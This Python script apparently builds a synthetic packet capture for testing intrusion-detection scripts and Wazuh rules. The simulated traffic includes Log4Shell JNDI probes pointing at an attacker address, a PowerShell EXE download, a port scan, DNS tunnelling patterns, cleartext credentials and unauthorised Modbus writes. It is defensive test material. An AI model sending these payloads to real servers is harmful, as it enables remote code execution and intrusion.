#!/usr/bin/env python3
"""
Build a synthetic capture that exercises the sensor scripts and Wazuh rules.

Usage:  python3 gen-test-pcap.py OUTPUT.pcap

Internal hosts use 192.168.10.0/24. Zeek treats documentation ranges
(TEST-NET) as private, so internet hosts use public addresses: the attacker
and the malicious address and domain are taken from the UK Cyber Defence
indicator lists, so the intel sync is tested with real list entries. Nothing
here is sent anywhere: the script only writes a file.
"""
import sys

from scapy.all import DNS, DNSQR, DNSRR, ICMP, IP, TCP, UDP, Ether, Raw, wrpcap  # noqa: F401
from scapy.layers.snmp import SNMP, SNMPget, SNMPvarbind
from scapy.layers.tls.extensions import ServerName, TLS_Ext_ServerName
from scapy.layers.tls.handshake import TLSClientHello
from scapy.layers.tls.record import TLS
from scapy.asn1.asn1 import ASN1_OID

CLIENT = "192.168.10.50"
SERVER = "192.168.10.10"
RESOLVER = "192.168.10.2"
INTERNET = "52.84.0.10"                          # an ordinary internet server
PLC = "192.168.10.20"                            # a Modbus/TCP controller
ATTACKER = "45.141.233.34"                       # lists/hive/hive-attacker-ips
MALICIOUS_IP = "196.251.85.62"                   # lists/malicious-ioc/malicious-ip
MALICIOUS_DOMAIN = "instagram.archive.com.im"    # lists/malicious-ioc/malicious-domains

packets = []
clock = [1764900000.0]


def emit(pkt):
    clock[0] += 0.001
    frame = Ether() / pkt
    frame.time = clock[0]
    packets.append(frame)


def tcp_session(src, sport, dst, dport, client_payloads=(), server_payloads=(), close=True):
    """A complete TCP session: handshake, alternating payloads, FIN close."""
    cseq, sseq = 1000, 5000
    emit(IP(src=src, dst=dst) / TCP(sport=sport, dport=dport, flags="S", seq=cseq))
    emit(IP(src=dst, dst=src) / TCP(sport=dport, dport=sport, flags="SA", seq=sseq, ack=cseq + 1))
    cseq += 1
    sseq += 1
    emit(IP(src=src, dst=dst) / TCP(sport=sport, dport=dport, flags="A", seq=cseq, ack=sseq))
    for i in range(max(len(client_payloads), len(server_payloads))):
        if i < len(client_payloads):
            data = client_payloads[i]
            emit(IP(src=src, dst=dst) / TCP(sport=sport, dport=dport, flags="PA", seq=cseq, ack=sseq) / Raw(data))
            cseq += len(data)
            emit(IP(src=dst, dst=src) / TCP(sport=dport, dport=sport, flags="A", seq=sseq, ack=cseq))
        if i < len(server_payloads):
            data = server_payloads[i]
            emit(IP(src=dst, dst=src) / TCP(sport=dport, dport=sport, flags="PA", seq=sseq, ack=cseq) / Raw(data))
            sseq += len(data)
            emit(IP(src=src, dst=dst) / TCP(sport=sport, dport=dport, flags="A", seq=cseq, ack=sseq))
    if close:
        emit(IP(src=src, dst=dst) / TCP(sport=sport, dport=dport, flags="FA", seq=cseq, ack=sseq))
        emit(IP(src=dst, dst=src) / TCP(sport=dport, dport=sport, flags="FA", seq=sseq, ack=cseq + 1))
        emit(IP(src=src, dst=dst) / TCP(sport=sport, dport=dport, flags="A", seq=cseq + 1, ack=sseq + 1))


def dns(qname, answer=None, qtype="A", rcode=0, sport=40000, src=CLIENT):
    q = IP(src=src, dst=RESOLVER) / UDP(sport=sport, dport=53) / DNS(id=sport & 0xFFFF, rd=1, qd=DNSQR(qname=qname, qtype=qtype))
    emit(q)
    an = DNSRR(rrname=qname, type=qtype, ttl=300, rdata=answer) if answer else None
    emit(IP(src=RESOLVER, dst=src) / UDP(sport=53, dport=sport) /
         DNS(id=sport & 0xFFFF, qr=1, rd=1, ra=1, rcode=rcode, qd=DNSQR(qname=qname, qtype=qtype), an=an))


def main(out):
    # --- DNS: ordinary answers, a long tunnelling-style name, NXDOMAIN burst,
    # --- many distinct subdomains (UKCD::DNS_Tunnelling) and an intel domain.
    dns("www.example.com", "93.184.215.14", sport=40001)
    dns("a" * 60 + "." + "b" * 60 + ".tunnel-test.example", "192.0.2.1", sport=40002)
    for i in range(60):
        dns(f"qx{i:03d}kdj{i * 7:04d}.example.net", rcode=3, sport=41000 + i)
    for i in range(200):
        dns(f"{i:04x}deadbeef{i * 13:06x}.exfil-test.example", "192.0.2.9", qtype="A", sport=42000 + i)
    dns(MALICIOUS_DOMAIN, MALICIOUS_IP, sport=40003)

    # --- Port scan: one internal host refuses 30 ports (REJ).
    for p in range(20, 50):
        emit(IP(src=ATTACKER, dst=SERVER) / TCP(sport=50000 + p, dport=p, flags="S", seq=1))
        emit(IP(src=SERVER, dst=ATTACKER) / TCP(sport=p, dport=50000 + p, flags="RA", seq=0, ack=2))

    # --- Inbound RDP from the internet that the server accepted.
    tcp_session(ATTACKER, 51515, SERVER, 3389,
                client_payloads=[b"\x03\x00\x00\x13\x0e\xe0\x00\x00\x00\x00\x00\x01\x00\x08\x00\x03\x00\x00\x00"],
                server_payloads=[b"\x03\x00\x00\x13\x0e\xd0\x00\x00\x12\x34\x00\x02\x00\x08\x00\x01\x00\x00\x00"])

    # --- Outbound SMB to the internet.
    tcp_session(CLIENT, 51000, INTERNET, 445, client_payloads=[b"\x00\x00\x00\x2f\xffSMB"], server_payloads=[b"\x00\x00\x00\x04\x00\x00\x00\x00"])

    # --- Connection to the intel address.
    tcp_session(CLIENT, 51001, MALICIOUS_IP, 8443, client_payloads=[b"hello"], server_payloads=[b"world"])

    # --- HTTP: PowerShell downloading an EXE by IP address, with basic auth.
    exe = b"MZ\x90\x00" + b"\x00" * 60 + b"This program cannot be run in DOS mode." + b"\x00" * 200
    req = (b"GET /payload/update.exe HTTP/1.1\r\nHost: " + INTERNET.encode() + b"\r\n"
           b"User-Agent: Mozilla/5.0 (Windows NT; Windows NT 10.0; en-GB) WindowsPowerShell/5.1.19041.1\r\n"
           b"Authorization: Basic YWRtaW46cGFzc3dvcmQ=\r\n\r\n")
    resp = (b"HTTP/1.1 200 OK\r\nContent-Type: application/octet-stream\r\nContent-Length: "
            + str(len(exe)).encode() + b"\r\n\r\n" + exe)
    tcp_session(CLIENT, 52000, INTERNET, 80, client_payloads=[req], server_payloads=[resp])

    # --- HTTP: Log4Shell probes from the internet, in the URL and in the User-Agent.
    req = (b"GET /?x=${jndi:ldap://45.141.233.34:1389/a} HTTP/1.1\r\nHost: www.victim.example\r\n"
           b"User-Agent: Mozilla/5.0\r\n\r\n")
    tcp_session(ATTACKER, 52001, SERVER, 80, client_payloads=[req], server_payloads=[b"HTTP/1.1 404 Not Found\r\nContent-Length: 0\r\n\r\n"])
    req = (b"GET / HTTP/1.1\r\nHost: www.victim.example\r\n"
           b"User-Agent: ${jndi:ldap://45.141.233.34:1389/a}\r\n\r\n")
    tcp_session(ATTACKER, 52002, SERVER, 80, client_payloads=[req], server_payloads=[b"HTTP/1.1 404 Not Found\r\nContent-Length: 0\r\n\r\n"])

    # --- TLS client hello to a DNS-over-HTTPS provider.
    hello = TLS(msg=[TLSClientHello(ext=[TLS_Ext_ServerName(servernames=[ServerName(servername=b"dns.google")])])])
    tcp_session(CLIENT, 53000, INTERNET, 443, client_payloads=[bytes(hello)], server_payloads=[])

    # --- FTP login in cleartext.
    tcp_session(CLIENT, 54000, SERVER, 21,
                client_payloads=[b"USER backup\r\n", b"PASS Secret123\r\n", b"QUIT\r\n"],
                server_payloads=[b"220 ready\r\n", b"331 password please\r\n", b"230 logged in\r\n", b"221 bye\r\n"])

    # --- SNMP with the default community string.
    pdu = SNMP(community="public", PDU=SNMPget(varbindlist=[SNMPvarbind(oid=ASN1_OID("1.3.6.1.2.1.1.1.0"))]))
    emit(IP(src=CLIENT, dst=SERVER) / UDP(sport=55000, dport=161) / pdu)
    emit(IP(src=SERVER, dst=CLIENT) / UDP(sport=161, dport=55000) /
         SNMP(community="public", PDU=SNMPget(varbindlist=[SNMPvarbind(oid=ASN1_OID("1.3.6.1.2.1.1.1.0"))])))

    # --- Modbus/TCP: an internal host that is not an approved ICS host writes a
    # --- holding register and tries an unsupported function (exception), and
    # --- an internet host reads the device identification.
    tcp_session(CLIENT, 56000, PLC, 502,
                client_payloads=[bytes.fromhex("0001000000060106000100ff"),
                                 bytes.fromhex("0002000000020141")],
                server_payloads=[bytes.fromhex("0001000000060106000100ff"),
                                 bytes.fromhex("00020000000301c101")])
    tcp_session(ATTACKER, 56001, PLC, 502,
                client_payloads=[bytes.fromhex("000300000005012b0e0100")],
                server_payloads=[bytes.fromhex("00030000000301ab01")])

    # Advance the clock so SumStats epochs and the conn timeouts complete.
    clock[0] += 900
    emit(IP(src=CLIENT, dst=RESOLVER) / ICMP())

    wrpcap(out, packets)


if __name__ == "__main__":
    if len(sys.argv) != 2:
        sys.exit(__doc__)
    main(sys.argv[1])
